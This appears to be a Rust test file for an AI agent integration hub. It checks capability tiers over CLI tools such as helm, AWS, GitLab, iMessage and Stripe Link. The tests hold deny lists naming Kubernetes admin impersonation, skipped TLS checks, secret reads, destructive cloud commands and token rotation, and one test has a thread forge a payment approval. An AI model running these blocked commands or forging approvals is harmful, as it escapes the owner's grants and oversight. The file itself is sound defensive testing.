        ("helm", &["list", "--kube-insecure-skip-tls-verify"], "--kube-insecure-skip-tls-verify"),
        ("helm", &["list", "--kube-as-user=admin"], "--kube-as-user"),
        ("helm", &["list", "--kube-as-group", "system:masters"], "--kube-as-group"),
        ("resend", &["emails", "list", "--api-key=re_x"], "--api-key"),
        ("alibaba-cloud", &["oss", "ls", "-i", "LTAIx"], "-i"),
        ("alibaba-cloud", &["oss", "ls", "--skip-verify-cert"], "--skip-verify-cert"),
        ("alibaba-cloud", &["ecs", "DescribeRegions", "--auto-plugin-install:true"], "--auto-plugin-install"),
        ("alibaba-cloud", &["ecs", "DescribeRegions", "--auto-plugin-install-enable-pre=true"], "--auto-plugin-install-enable-pre"),
    ] {
        for granted in [ReadOnly, Standard, Admin] {
            let why = plan_run_for_tier(catalog.get(id).unwrap(), "work", granted, &words(argv)).unwrap_err();
            assert!(why.contains(flag), "{id}: {argv:?} at {granted:?}: {why}");
        }
    }
    // It has too little to run at Read-only, so it offers no such level: a
    // grant or a profile left there runs nothing, not even `version`.
    assert_eq!(tofu.offered_tiers(), vec![Standard, Admin]);
    for (granted, own) in [(ReadOnly, ReadOnly), (ReadOnly, Standard), (ReadOnly, Admin), (Standard, ReadOnly)] {
        for argv in [&["version"][..], &["destroy", "-auto-approve"], &["-chdir=infra", "state", "list"]] {
            assert!(tier_allows_offered(&tofu.tier_rules(), &tofu.offered_tiers(), granted, own, &words(argv)).unwrap_err().contains("below every level"), "{argv:?}: {granted:?} on {own:?}");
        }
    }
    assert_eq!(tier_allows_offered(&tofu.tier_rules(), &tofu.offered_tiers(), Standard, Standard, &words(&["-chdir=infra", "plan"])), Ok(()));
    // The same for Agent Browser, Playwright and Baku.
    let dropped: [(&str, &[CapabilityTier], &[&str]); 3] = [("agent-browser", &[Standard, Admin], &["open", "https://example.com"]), ("playwright", &[Standard], &["test", "--list"]), ("blender", &[Standard], &["--session", "pill-setup", "session.ping"])];
    for (id, offered, argv) in dropped {
        let entry = catalog.get(id).unwrap();
        assert_eq!(entry.offered_tiers(), offered, "{id}");
        for (granted, own) in [(ReadOnly, ReadOnly), (ReadOnly, Standard), (Standard, ReadOnly)] {
            for argv in [argv, &["--version"], &[]] {
                assert!(tier_allows_offered(&entry.tier_rules(), &entry.offered_tiers(), granted, own, &words(argv)).unwrap_err().contains("below every level"), "{id}: {argv:?}: {granted:?} on {own:?}");
            }
        }
        for tier in offered {
            assert_eq!(tier_allows_offered(&entry.tier_rules(), &entry.offered_tiers(), *tier, *tier, &words(argv)), Ok(()), "{id}: {argv:?} at {tier:?}");
            assert!(plan_run_for_tier(entry, "work", *tier, &words(argv)).is_ok(), "{id}: {argv:?} at {tier:?}");
        }
    }
    // `trace snapshot` serves a page and runs the blocked `cli`'s commands, so
    // no level runs it; its neighbours run.
    let playwright = catalog.get("playwright").unwrap();
    for argv in [&["trace", "snapshot", "1"][..], &["trace", "snapshot", "1", "--serve"]] {
        let why = plan_run_for_tier(playwright, "work", Standard, &words(argv)).unwrap_err();
        assert!(why.contains("trace snapshot"), "{argv:?}: {why}");
    }
    assert!(plan_run_for_tier(playwright, "work", Standard, &words(&["trace", "actions"])).is_ok());
    // vdirsyncer has nothing to run at Read-only, so it offers no such level.
    let vdirsyncer = catalog.get("vdirsyncer").unwrap();
    assert_eq!(vdirsyncer.offered_tiers(), vec![Standard]);
    for (granted, own) in [(ReadOnly, Standard), (Standard, ReadOnly)] {
        assert!(tier_allows_offered(&vdirsyncer.tier_rules(), &vdirsyncer.offered_tiers(), granted, own, &words(&["sync"])).unwrap_err().contains("below every level"), "{granted:?} on {own:?}");
    }
}

/// The same through the hub: an AWS profile its owner keeps at Read-only,
/// given to its place at Standard. A read reaches the machine that keeps
/// it; a write is refused before any machine is asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_read_only_aws_profile_is_never_sent_a_write() {
    let mut w = World::open("integrations-proxy-aws-read-only", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "aws", "default_node": studio }));
    let work = w.client.created("integration.profile_add", json!({ "integration_id": "aws", "name": "Work", "slug": "work", "account_label": "octo", "capability_tier": "read_only", "fields": { "access_key_id": "AKIAEXAMPLE" } }));
    w.hub.signed_in(&work);
    w.grant("aws", "standard");
    let read = ["ec2", "describe-instances", "--region", "eu-west-1"];
    let call = w.call(EXEC_TOOL, json!({ "integration": "aws", "args": read })).await;
    let order = w.studio_runs_for(&call, "{}").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.argv == words(&read)), "{:?}", order.op);
    assert_eq!(w.result(&call).await.error, None);
    for write in [&["ec2", "terminate-instances", "--instance-ids", "i-1"][..], &["s3", "rm", "s3://b/k"], &["iam", "delete-user", "--user-name", "u"], &["secretsmanager", "get-secret-value", "--secret-id", "s"]] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "aws", "args": write })).await;
        assert!(why.contains("read-only"), "{write:?}: {why}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "no write is sent the studio");
}

/// `itm_01MAGMPQAF4YGT20F68XZFDRYD`: the same for a Mac's Messages. Kept at
/// Read-only and given at Standard, or kept at Admin and given at Read-only,
/// its chats are read and `send` is refused before the Mac is asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_read_only_imessage_profile_never_sends() {
    for (own, granted) in [("read_only", "standard"), ("admin", "read_only")] {
        let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
        let mut w = World::open_with(&format!("integrations-proxy-imessage-{granted}"), &features, Runs::Laptop, |hub, plugins, _| {
            let to = plugins.join("integrations").join("imessage");
            std::fs::create_dir_all(&to).unwrap();
            std::fs::copy(self::plugins().join("integrations/imessage/pill-plugin.json"), to.join("pill-plugin.json")).unwrap();
            hub.stop();
            hub.start_again();
        })
        .await;
        let studio = w.studio_id.clone();
        w.client.done("integration.connect", json!({ "integration_id": "imessage", "default_node": studio }));
        let mac = w.client.created("integration.profile_add", json!({ "integration_id": "imessage", "name": "Mac", "slug": "mac", "account_label": "octo", "capability_tier": own }));
        w.hub.signed_in(&mac);
        w.grant("imessage", granted);
        let read = ["chats", "--limit", "5", "--json"];
        let call = w.call(EXEC_TOOL, json!({ "integration": "imessage", "args": read })).await;
        let order = w.studio_runs_for(&call, "{}").await;
        assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.argv == words(&read)), "{:?}", order.op);
        assert_eq!(w.result(&call).await.error, None);
        for send in [&["send", "--to", "+15555550100", "--text", "hi"][..], &["send", "--chat-id", "1", "--file", "a.png"]] {
            let why = w.refused(EXEC_TOOL, json!({ "integration": "imessage", "args": send })).await;
            assert!(why.contains("read-only"), "{own} given at {granted}: {send:?}: {why}");
        }
        assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "no message is sent the Mac");
    }
}

/// `#20329`: the hold is for calls from elsewhere alone. On the machine
/// that keeps GitLab a standard or admin grant keeps `api` and writes (the
/// rotations stay blocked at every level), a routine's gate there keeps
/// its grant while one on another machine is held to read-only, and its
/// triggers (`prs.opened`, `issues.created`) plan on their host as before.
#[test]
fn gitlabs_own_machine_keeps_its_grant_and_its_triggers() {
    use pill_hub::integrations::{plan_routine_poll, plan_trigger, proxy_granted, RoutineUse};
    use pill_proto::integrations_exec::tier_allows_offered;
    use CapabilityTier::{Admin, ReadOnly, Standard};
    let catalog = Catalog::load(&plugins());
    let gitlab = catalog.get("gitlab").expect("gitlab is bundled");
    assert!(gitlab.proxy_allowed(), "on by default (#26009)");
    let (rules, offered) = (gitlab.tier_rules(), gitlab.offered_tiers());
    let runs = |granted: CapabilityTier, argv: &[&str]| tier_allows_offered(&rules, &offered, granted, Admin, &words(argv)).is_ok();
    for granted in [ReadOnly, Standard, Admin] {
        assert_eq!(proxy_granted(gitlab, granted, true), ReadOnly, "{granted:?} from elsewhere");
        assert_eq!(proxy_granted(gitlab, granted, false), granted, "{granted:?} on its own machine");
        assert!(runs(proxy_granted(gitlab, granted, true), &["mr", "list"]));
        assert!(!runs(proxy_granted(gitlab, granted, true), &["api", "user"]) && !runs(proxy_granted(gitlab, granted, true), &["mr", "merge", "7"]));
    }
    for granted in [Standard, Admin] {
        let local = proxy_granted(gitlab, granted, false);
        assert!(runs(local, &["api", "user"]) && runs(local, &["mr", "merge", "7"]), "{granted:?} keeps its grant on the host");
        for rotate in [&["token", "rotate", "--self"][..], &["token", "rot", "--self"]] {
            assert!(plan_run(gitlab, "work", &words(rotate)).unwrap_err().contains("blocked"), "{rotate:?}");
        }
    }
    // A routine's gate: on the host, as given; from another machine, held.
    let (studio, laptop) = (node(1), node(2));
    let used = |tier: CapabilityTier| RoutineUse { profile: None, access: EffectiveIntegrationAccess { capability_tier: tier, ..access("gitlab", Some(studio.clone())) }, owner_proxy: None };
    let poll = |argv: &[&str]| pill_proto::IntegrationPollSpec { integration_id: "gitlab".into(), profile_id: "default".into(), args: words(argv), tier: None };
    let (host, run) = plan_routine_poll(gitlab, &poll(&["api", "user"]), &used(Admin), &studio).unwrap();
    assert!(host == studio && !run.proxied);
    let why = plan_routine_poll(gitlab, &poll(&["api", "user"]), &used(Admin), &laptop).unwrap_err();
    assert!(why.contains("proxy_max_tier"), "{why}");
    let (host, run) = plan_routine_poll(gitlab, &poll(&["mr", "list"]), &used(Admin), &laptop).unwrap();
    assert!(host == studio && run.proxied);
    // Its triggers, on their host, at standard: as before.
    for id in ["prs.opened", "issues.created"] {
        let watch: pill_proto::IntegrationTriggerWatch = serde_json::from_value(json!({ "integration_id": "gitlab", "profile_id": "default", "trigger_id": id })).unwrap();
        let (host, planned) = plan_trigger(gitlab, &watch, &used(Standard), false, "epoch-1").unwrap_or_else(|why| panic!("{id}: {why}"));
        assert_eq!(host, studio, "{id}");
        assert_eq!(planned.run.argv.first().map(String::as_str), Some("api"), "{id}");
    }
    // `#20329` Review 1 P2-1: a profile signed in with the manifest's
    // read-only token (`read_api`), given to its place at read-only, still
    // plans both triggers: their pinned `api` polls are the manifest's own
    // words, never held to the read-only list a caller is.
    let bot: pill_proto::IntegrationProfileRow = serde_json::from_value(json!({
        "id": "ipf_01ARZ3NDEKTSV4RRFFQ69G5F99", "integration_id": "gitlab", "name": "Bot", "slug": "bot", "provider": "token",
        "fields": { "host": "gitlab.com" }, "capability_tier": "read_only", "created_at": 0, "updated_at": 0, "rev": 0, "created_rev": 0
    }))
    .unwrap();
    let read_only = RoutineUse { profile: Some(bot), access: EffectiveIntegrationAccess { capability_tier: ReadOnly, ..access("gitlab", Some(studio.clone())) }, owner_proxy: None };
    for id in ["prs.opened", "issues.created"] {
        let watch: pill_proto::IntegrationTriggerWatch = serde_json::from_value(json!({ "integration_id": "gitlab", "profile_id": "bot", "trigger_id": id })).unwrap();
        let (host, planned) = plan_trigger(gitlab, &watch, &read_only, false, "epoch-1").unwrap_or_else(|why| panic!("{id} at read-only: {why}"));
        assert_eq!(host, studio, "{id}");
        assert_eq!((planned.run.profile.as_str(), planned.run.argv.first().map(String::as_str)), ("bot", Some("api")), "{id}");
    }
    // A caller's own `api` at that read-only grant is still refused.
    assert!(tier_allows_offered(&rules, &offered, ReadOnly, ReadOnly, &words(&["api", "user"])).is_err());
}

/// First-Class Stripe Link UX, with built-in routing removed
/// (ask_01MAEVZ66A72XBWT3GDZJCTFD4): a thread with two Link accounts names
/// the one it pays from (which one belongs in its project's wiki and rules),
/// and the hub never adds a card the caller did not name; a request waiting
/// on approval is kept as one outward action and one Inbox ask, which
/// settles by itself once the outbound check finds it approved; no routing
/// tool is offered; and the owner's wallet is rebuilt field by field, never
/// a card's number.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn stripe_link_names_its_account_follows_a_spend_request_and_shows_the_owners_wallet() {
    let mut w = World::open("integrations-proxy-link-ux", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "stripe-link", "default_node": studio }));
    let personal = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Personal", "slug": "personal", "provider": "payments", "capability_tier": "admin" }));
    w.hub.signed_in(&personal);
    let business = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Business", "slug": "business", "provider": "payments", "capability_tier": "admin" }));
    w.hub.signed_in(&business);
    w.grant("stripe-link", "standard");

    // The catalog says no route, and no routing tool is offered.
    let call = w.call("integration_catalog", json!({ "query": "stripe" })).await;
    let listed = w.result(&call).await;
    assert!(!listed.content.contains("\"routed\""), "{}", listed.content);
    for gone in ["integration_routing_get", "integration_routing_set"] {
        let refused = w.refused(gone, json!({ "integration": "stripe-link" })).await;
        assert!(!refused.is_empty(), "`{gone}` is no tool");
    }

    // A payment naming no account, of two: the thread is asked to name one.
    let create = ["spend-request", "create", "--merchant-name", "Example Shop", "--merchant-url", "https://shop.example.com", "--amount", "2500", "--currency", "usd", "--context", "Order 42", "--format", "json"];
    let refused = w.refused(EXEC_TOOL, json!({ "integration": "stripe-link", "args": create })).await;
    assert!(refused.contains("name one of stripe-link's profiles") && refused.contains("personal") && refused.contains("business"), "{refused}");

    // Named, with its own card: run as that account, the card as given.
    let mut with_card: Vec<&str> = create.to_vec();
    with_card.extend(["--payment-method-id", "csmrpd_123"]);
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": with_card })).await;
    let printed = json!([{ "id": "lsrq_001", "status": "pending_approval", "merchant_name": "Example Shop", "amount": 2500, "currency": "usd", "approval_url": "https://app.link.com/approve/lsrq_001", "payment_method_id": "csmrpd_123", "context": "Order 42" }]).to_string();
    let order = w.studio_runs_for(&call, &printed).await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.profile, "personal", "the named account");
    assert_eq!(run.argv.iter().filter(|a| *a == "--payment-method-id").count(), 1, "the caller's card alone: {:?}", run.argv);
    let ran: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!(ran["pill_auto_resume"].as_bool(), Some(true), "{ran}");
    assert!(ran.get("routed_payment_method_id").is_none() && ran.get("routed_from").is_none(), "{ran}");
    let ask = ran["pill_ask_id"].as_str().expect("an Inbox ask").to_owned();
    assert!(ran["pill_outward_id"].as_str().is_some(), "{ran}");
    let row = w.client.get("row", json!({ "kind": "ask", "id": ask }))["row"].clone();
    let part = row["parts"][0]["spec"].clone();
    assert_eq!((part["kind"].as_str(), part["spend_request_id"].as_str(), part["approval_url"].as_str(), part["profile"].as_str()), (Some("spend"), Some("lsrq_001"), Some("https://app.link.com/approve/lsrq_001"), Some("Personal")), "{row}");
    assert_eq!(row["state"], "open");

    // Approved in a currency that cannot be read: no yes. The ask stays
    // open and says why, its action is left open with no amount guessed,
    // and nothing asks Link on: it has said all it will.
    let order = tokio::time::timeout(QUICK, w.studio.until("the first check", order_of)).await.expect("the hub checks");
    let unread = IntegrationRunOutput { exit_code: Some(0), stdout: json!([{ "id": "lsrq_001", "status": "approved", "amount": 9900, "currency": "usd-or-so" }]).to_string(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 9, live_view_url: None };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(unread) })).await;
    let id = ask.clone();
    let client = &mut w.client;
    let held = wait("the ask says why", QUICK, || {
        let row = client.get("row", json!({ "kind": "ask", "id": id }))["row"].clone();
        (row["parts"][0]["spec"]["next_action"]["kind"] == "currency_unreadable").then_some(row)
    });
    let spec = &held["parts"][0]["spec"];
    assert_eq!((held["state"].as_str(), spec["approval_status"].as_str(), spec["amount"].as_i64(), spec["currency"].as_str()), (Some("open"), Some("requires_action"), Some(2500), Some("USD")), "{held}");
    assert!(held["parts"][0].get("answer").is_none_or(Value::is_null), "{held}");

    // Its action is written after its ask.
    let client = &mut w.client;
    let action = wait("its action says so", QUICK, || {
        let row = client.get("row", json!({ "kind": "outward_action", "id": ran["pill_outward_id"] }))["row"].clone();
        row["summary"].as_str().is_some_and(|s| s.contains("not confirmed")).then_some(row)
    });
    assert_eq!(action["status"], "open", "{action}");
    assert!(!action.to_string().contains("99.00") && !action["summary"].as_str().unwrap().contains("approved"), "{action}");
    assert!(tokio::time::timeout(Duration::from_secs(7), w.studio.until("a check of a held request", order_of)).await.is_err(), "a held yes is not polled on");

    // The member's own check: at the read-only level, never a card;
    // approved, and read, the ask is answered through the provider.
    let checked = link_check(&w, &ask);
    let order = tokio::time::timeout(QUICK, w.studio.until("the check", order_of)).await.expect("the hub checks");
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["spend-request", "retrieve", "lsrq_001", "--format", "json"]));
    assert!(run.blocked_flags.iter().any(|rule| rule.flag == "--include"), "never a card: {:?}", run.blocked_flags);
    let approved = IntegrationRunOutput { exit_code: Some(0), stdout: json!([{ "id": "lsrq_001", "status": "approved", "amount": 2500, "currency": "usd" }]).to_string(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 9, live_view_url: None };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(approved) })).await;
    let checked = checked.await.unwrap().expect("checked");
    assert_eq!((checked["output"]["approval_status"].as_str(), checked["output"]["settled"].as_bool()), (Some("approved"), Some(true)), "{checked}");
    let id = ask.clone();
    let client = &mut w.client;
    wait("the ask settled", QUICK, || {
        let row = client.get("row", json!({ "kind": "ask", "id": id }))["row"].clone();
        (row["state"] == "answered").then_some(row)
    });
    let row = w.client.get("row", json!({ "kind": "ask", "id": ask }))["row"].clone();
    assert_eq!((row["parts"][0]["answer"]["value"]["kind"].as_str(), row["parts"][0]["answer"]["through"].as_str()), (Some("yes"), Some("payment_provider")), "{row}");

    // A call naming the other account is never given a card.
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "business", "args": ["mpp", "pay", "https://api.example.com/paid", "--context", "x", "--format", "json"] })).await;
    let order = w.studio_runs_for(&call, "{}\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.profile, "business");
    assert!(!run.argv.iter().any(|a| a == "--payment-method-id"), "{:?}", run.argv);
    assert!(w.result(&call).await.error.is_none());

    // A payment call with a flag first, `=` or not, runs nothing: every
    // level has a list, read at the caller's first word, and a
    // `--format=json` there may take the next words as its values
    // (`itm_01MA6QHKP3F6RWJ1N98G6AJCJV`).
    for lead in [json!(["--format=json", "spend-request", "create", "--amount", "100", "--currency", "usd"]), json!(["--format", "json", "spend-request", "create", "--amount", "100", "--currency", "usd"])] {
        let refused = w.refused(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": lead })).await;
        assert!(refused.contains("the subcommand must come first, with no leading flags"), "{refused}");
    }
    // Its flag after the subcommand: followed (its outward action), and
    // never given a card it did not name.
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "create", "--format=json", "--amount", "100", "--currency", "usd", "--merchant-name", "Kiosk"] })).await;
    let order = w.studio_runs_for(&call, &json!([{ "id": "lsrq_002", "status": "created", "amount": 100, "currency": "usd", "merchant_name": "Kiosk" }]).to_string()).await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(!run.argv.iter().any(|a| a == "--payment-method-id"), "{:?}", run.argv);
    let ran: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert!(ran["pill_outward_id"].as_str().is_some(), "followed: {ran}");
    assert!(ran.get("pill_auto_resume").is_none() && ran.get("pill_ask_id").is_none(), "no ask, nothing to wait on: {ran}");
    // A caller's own card in camelCase is its own: never a second one.
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "create", "--amount", "100", "--currency", "usd", "--paymentMethodId", "csmrpd_mine"] })).await;
    let order = w.studio_runs_for(&call, &json!([{ "id": "lsrq_003", "status": "created", "amount": 100, "currency": "usd" }]).to_string()).await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(!run.argv.iter().any(|a| a == "--payment-method-id" || a == "csmrpd_123"), "{:?}", run.argv);
    assert!(w.result(&call).await.error.is_none());

    // A thread never names a provider's request on its own spend ask, and a
    // spend ask of its own is never settled by the provider's status.
    let forged = json!({
        "title": "Approve 5000.00 USD to X",
        "context": "A purchase for the project's domain renewal; approving lets the thread pay X for it, denying stops it.",
        "parts": [{ "kind": "spend", "vendor": "X", "item": "Domain", "amount": 500000, "currency": "USD", "how_often": "once", "spend_request_id": "lsrq_004", "integration_id": "stripe-link" }],
        "blocking": false,
    });
    let refused = w.refused("ask_raise", forged.clone()).await;
    assert!(refused.contains("hub's alone"), "{refused}");
    let mut plain = forged.clone();
    plain["parts"][0].as_object_mut().unwrap().retain(|k, _| !matches!(k.as_str(), "spend_request_id" | "integration_id"));
    let call = w.call("ask_raise", plain).await;
    let raised = w.result(&call).await;
    assert!(raised.error.is_none(), "{raised:?}");
    let mine_id = raised.content.split(|c: char| !(c.is_ascii_alphanumeric() || c == '_')).find(|w| w.starts_with("ask_") && w.len() == 30).expect("the ask's id in its answer").to_owned();
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "retrieve", "lsrq_004", "--format", "json"] })).await;
    w.studio_runs_for(&call, &json!([{ "id": "lsrq_004", "status": "approved", "amount": 500000, "currency": "usd", "merchant_name": "X" }]).to_string()).await;
    let ran: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert!(ran.get("pill_ask_id").is_none(), "the thread's own ask is never the provider's to settle: {ran}");
    let mine = w.client.get("row", json!({ "kind": "ask", "id": mine_id }))["row"].clone();
    assert_eq!(mine["state"], "open", "{mine}");

    // The owner's wallet: each account read on its machine, rebuilt.
    let mut client = w.hub.client();
    let read = tokio::task::spawn_blocking(move || client.try_get("read", json!({ "name": "integration.wallet_list", "args": { "integration_id": "stripe-link" } })));
    let listed = json!([{ "id": "csmrpd_123", "type": "card", "card": { "brand": "visa", "last4": "4242", "exp_month": 4, "exp_year": 2028, "number": "4242424242424242", "cvc": "123" }, "nickname": "Travel", "is_default": true }]).to_string();
    for _ in 0..2 {
        let order = w.studio_runs(&listed).await;
        let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
        assert_eq!(run.argv, words(&["payment-methods", "list", "--format", "json"]));
    }
    let wallet = read.await.unwrap().expect("the owner reads the wallet");
    let text = wallet.to_string();
    assert!(!text.contains("4242424242424242") && !text.contains("\"cvc\""), "{text}");
    let profiles = wallet["profiles"].as_array().cloned().unwrap_or_default();
    assert_eq!(profiles.len(), 2, "{wallet}");
    assert_eq!(profiles[0]["payment_methods"][0]["last4"], "4242", "{wallet}");
    assert_eq!(profiles[0]["status"], "ok");
    let _ = business;
}

/// Step 4b P2-A: a member's no in Inbox on a Link spend ask cancels the
/// request at Link (as the owner, at the standard level) and marks its
/// outward action cancelled from the answer itself, even once no watch
/// follows it (its lapse passed, so its watch ended at its first look, as
/// one does 15 minutes on or across a hub restart). A later retrieve of
/// that request raises no ask, starts no watch and says nothing to wait
/// on; Link still holding it open, it is cancelled there again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_no_in_inbox_cancels_at_link_with_no_watch_and_nothing_follows_it() {
    let mut w = World::open("integrations-proxy-link-deny", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "stripe-link", "default_node": studio }));
    let signed = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Personal", "slug": "personal", "provider": "payments", "capability_tier": "admin" }));
    w.hub.signed_in(&signed);
    w.grant("stripe-link", "standard");

    // A request waiting on approval whose lapse already passed: its watch
    // ends at its first look, before any check.
    let lapsed = now_ms() - 60_000;
    let pending = json!([{ "id": "lsrq_010", "status": "pending_approval", "merchant_name": "Example Shop", "amount": 2500, "currency": "usd", "approval_url": "https://app.link.com/approve/lsrq_010", "expires_at": lapsed }]).to_string();
    let create = ["spend-request", "create", "--merchant-name", "Example Shop", "--amount", "2500", "--currency", "usd", "--context", "Order 42", "--format", "json"];
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": create })).await;
    w.studio_runs_for(&call, &pending).await;
    let ran: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    let ask = ran["pill_ask_id"].as_str().expect("an Inbox ask").to_owned();
    let outward = ran["pill_outward_id"].as_str().expect("an outward action").to_owned();
    assert!(tokio::time::timeout(Duration::from_secs(7), w.studio.until("a check after the watch ended", order_of)).await.is_err(), "the watch ended unasked: nobody follows the request now");

    // The member says no in Inbox: cancelled at Link, as the owner.
    w.client.done("ask.answer", json!({ "ask": ask, "part": "spend", "value": { "kind": "no" }, "through": "the app" }));
    let order = w.studio_runs(&json!([{ "id": "lsrq_010", "status": "canceled" }]).to_string()).await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["spend-request", "cancel", "lsrq_010", "--format", "json"]));
    assert_eq!(run.profile, "personal", "the account it was made with");
    let id = outward.clone();
    let client = &mut w.client;
    let row = wait("the action cancelled", QUICK, || {
        let row = client.get("row", json!({ "kind": "outward_action", "id": id }))["row"].clone();
        (row["status"] == "cancelled").then_some(row)
    });
    assert!(row["summary"].as_str().is_some_and(|s| s.contains("cancelled at Link")), "{row}");

    // The thread retrieves it again, Link still holding it open: no ask,
    // no watch, nothing to wait on; cancelled there again, still marked.
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "retrieve", "lsrq_010", "--format", "json"] })).await;
    let still = json!([{ "id": "lsrq_010", "status": "pending_approval", "merchant_name": "Example Shop", "amount": 2500, "currency": "usd", "approval_url": "https://app.link.com/approve/lsrq_010" }]).to_string();
    w.studio_runs_for(&call, &still).await;
    let ran: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert!(ran.get("pill_ask_id").is_none() && ran.get("pill_auto_resume").is_none(), "nothing to wait on: {ran}");
    assert_eq!(ran["pill_outward_id"].as_str(), Some(outward.as_str()), "{ran}");
    let order = w.studio_runs(&json!([{ "id": "lsrq_010", "status": "canceled" }]).to_string()).await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["spend-request", "cancel", "lsrq_010", "--format", "json"]), "cancelled again, never checked");
    assert!(tokio::time::timeout(Duration::from_secs(7), w.studio.until("a check of a denied request", order_of)).await.is_err(), "no watch follows a denied request");
    let asks = w.client.get("rows", json!({ "kind": "ask" }));
    let named: Vec<&Value> = asks.as_array().unwrap().iter().filter(|a| a.to_string().contains("lsrq_010")).collect();
    assert_eq!(named.len(), 1, "never asked again: {asks}");
    let row = w.client.get("row", json!({ "kind": "outward_action", "id": outward }))["row"].clone();
    assert_eq!(row["status"], "cancelled", "{row}");
}

/// The member's `Check status` on a Link spend ask, waiting on its answer
/// while the test speaks for the machine.
fn link_check(w: &World, ask: &str) -> tokio::task::JoinHandle<Result<Value, String>> {
    let (mut client, ask) = (w.hub.client(), ask.to_owned());
    tokio::task::spawn_blocking(move || client.cmd("integration.spend_check", json!({ "ask_id": ask })).map_err(|why| format!("{why:?}")))
}

/// What the studio says it runs, for Stripe Link.
const LINK_FEATURES: [&str; 5] = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE];

/// A world whose thread pays with one Link account, `personal`.
async fn link_world(name: &str) -> World {
    let mut w = World::open(name, &LINK_FEATURES, Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "stripe-link", "default_node": studio }));
    let signed = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Personal", "slug": "personal", "provider": "payments", "capability_tier": "admin" }));
    w.hub.signed_in(&signed);
    w.grant("stripe-link", "standard");
    w
}

/// The thread's `spend-request <call> <id>`, Link printing `printed`: what
/// the thread is told.
async fn link_call(w: &mut World, call: &str, id: &str, printed: Value) -> Value {
    link_call_with(w, "personal", call, id, printed).await
}

/// The same with the Link account `profile`.
async fn link_call_with(w: &mut World, profile: &str, call: &str, id: &str, printed: Value) -> Value {
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": profile, "args": ["spend-request", call, id, "--format", "json"] })).await;
    w.studio_runs_for(&call, &json!([printed]).to_string()).await;
    serde_json::from_str(&w.result(&call).await.content).unwrap()
}

